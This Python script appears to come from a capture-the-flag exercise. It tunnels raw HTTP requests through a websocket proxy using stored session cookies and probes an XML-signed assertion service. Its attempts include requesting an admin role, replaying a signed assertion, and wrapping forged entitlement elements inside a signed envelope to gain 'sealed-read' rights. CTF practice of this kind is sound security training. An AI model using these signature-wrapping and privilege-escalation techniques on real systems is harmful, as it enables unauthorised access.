import asyncio, http.cookiejar, json, os, sys, websockets

PLATFORM = 'D:/buraq-ctf/_platform'
CJ_PATH = os.path.join(PLATFORM, 'cookies_m21.txt')
CF_PATH = os.path.join(PLATFORM, 'cf_cookies.json')

def get_cookies():
    cj = http.cookiejar.MozillaCookieJar(CJ_PATH)
    cj.load(ignore_discard=True, ignore_expires=True)
    if os.path.exists(CF_PATH):
        import requests as rq
        for c in json.load(open(CF_PATH)):
            cj.set_cookie(rq.cookies.create_cookie(c['name'], c['value'], domain=c['domain'], path=c['path'], secure=True))
    return '; '.join(f'{c.name}={c.value}' for c in cj)

ENTRY = sys.argv[1]

async def do_req(method, path, body=None):
    for attempt in range(3):
        try:
            url = f'wss://buraqctf.com/api/proxy/{ENTRY}'
            cookie = get_cookies()
            headers = {'Cookie': cookie, 'Origin': 'https://buraqctf.com', 'User-Agent': 'Mozilla/5.0'}
            async with websockets.connect(url, additional_headers=headers, max_size=None,
                                           ping_interval=None, close_timeout=5, open_timeout=15) as ws:
                if body is not None:
                    data = json.dumps(body) if isinstance(body, dict) else body
                    r = (f'{method} {path} HTTP/1.1\r\nHost: localhost\r\n'
                         f'Content-Type: application/json\r\nContent-Length: {len(data.encode("utf-8"))}\r\n'
                         f'Connection: close\r\n\r\n{data}')
                else:
                    r = f'{method} {path} HTTP/1.1\r\nHost: localhost\r\nConnection: close\r\n\r\n'
                await ws.send(r.encode('utf-8'))
                resp = b''
                try:
                    async for msg in ws:
                        resp += msg if isinstance(msg, bytes) else msg.encode()
                except:
                    pass
                s = resp.decode('utf-8', errors='replace')
                if '\r\n\r\n' in s:
                    h, b = s.split('\r\n\r\n', 1)
                    return int(h.split(' ', 2)[1]), b
                return 0, s
        except Exception as e:
            if attempt < 2:
                await asyncio.sleep(3)
            else:
                return -1, str(e)

async def main():
    # Test /assertion with parameters
    print("=== /assertion with role parameter ===")
    s, b = await do_req('POST', '/assertion', {'role': 'admin'})
    print(f'assertion role=admin: [{s}] {b}')
    
    await asyncio.sleep(1)
    s, b = await do_req('POST', '/assertion', {'role': 'sealed-read'})
    print(f'assertion role=sealed-read: [{s}] {b}')
    
    # Normal assertion
    await asyncio.sleep(1)
    s, b = await do_req('POST', '/assertion', {})
    xml = json.loads(b)['xml']
    print(f'\nassert: {xml}')
    
    import xml.etree.ElementTree as ET
    root = ET.fromstring(xml)
    aid = root.find('Assertion').get('Id')
    sig = root.find('Signature').text
    
    # Maybe the XML for /entitle needs the signed assertion XML? Like the xml field IS the assertion envelope?
    await asyncio.sleep(1)
    # Get identity first
    s, b = await do_req('POST', '/verify', {'xml': xml})
    reader_id = json.loads(b)['identity']
    
    # Try: xml field = the assertion envelope XML (not entitlement xml)
    await asyncio.sleep(1)
    s, b = await do_req('POST', '/entitle', {'identity': reader_id, 'xml': xml})
    print(f'\nentitle with assertion xml: [{s}] {b}')
    
    # Maybe /entitle expects both a signed assertion AND entitlement xml in one envelope?
    ns = 'urn:archive:entitlements'
    combined = (f'<Envelope>'
                f'<Assertion Id="{aid}"><Role>reader</Role></Assertion>'
                f'<Signature Reference="#{aid}">{sig}</Signature>'
                f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights>'
                f'</Envelope>')
    await asyncio.sleep(1)
    s, b = await do_req('POST', '/entitle', {'identity': reader_id, 'xml': combined})
    print(f'entitle combined: [{s}] {b}')
    
    # Maybe the identity namespace matters
    id_ns = 'urn:archive:identity'
    await asyncio.sleep(1)
    # Try assertion WITH identity namespace
    ns_assertion = (f'<Envelope>'
                    f'<Assertion xmlns="{id_ns}" Id="{aid}"><Role>reader</Role></Assertion>'
                    f'<Signature Reference="#{aid}">{sig}</Signature>'
                    f'</Envelope>')
    s, b = await do_req('POST', '/verify', {'xml': ns_assertion})
    print(f'\nverify with ns assertion: [{s}] {b}')
    
    # Maybe the XML serialization matters - try xml_declaration
    et_root = ET.fromstring(xml)
    # ET.tostring with xml_declaration
    await asyncio.sleep(1)
    xml_decl = "<?xml version='1.0' encoding='utf-8'?>" + xml
    s, b = await do_req('POST', '/verify', {'xml': xml_decl})
    print(f'verify with xml_declaration: [{s}] {b}')
    
    # Try byte string for content-length
    await asyncio.sleep(1)
    # Just send raw bytes to see
    body_str = json.dumps({"identity": reader_id, "xml": f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights>'})
    print(f'\nBody bytes length: {len(body_str.encode("utf-8"))}, str length: {len(body_str)}')
    s, b = await do_req('POST', '/entitle', {"identity": reader_id, "xml": f'<Rights xmlns="{ns}"><Right>sealed-read</Right></Rights>'})
    print(f'entitle: [{s}] {b}')

asyncio.run(main())
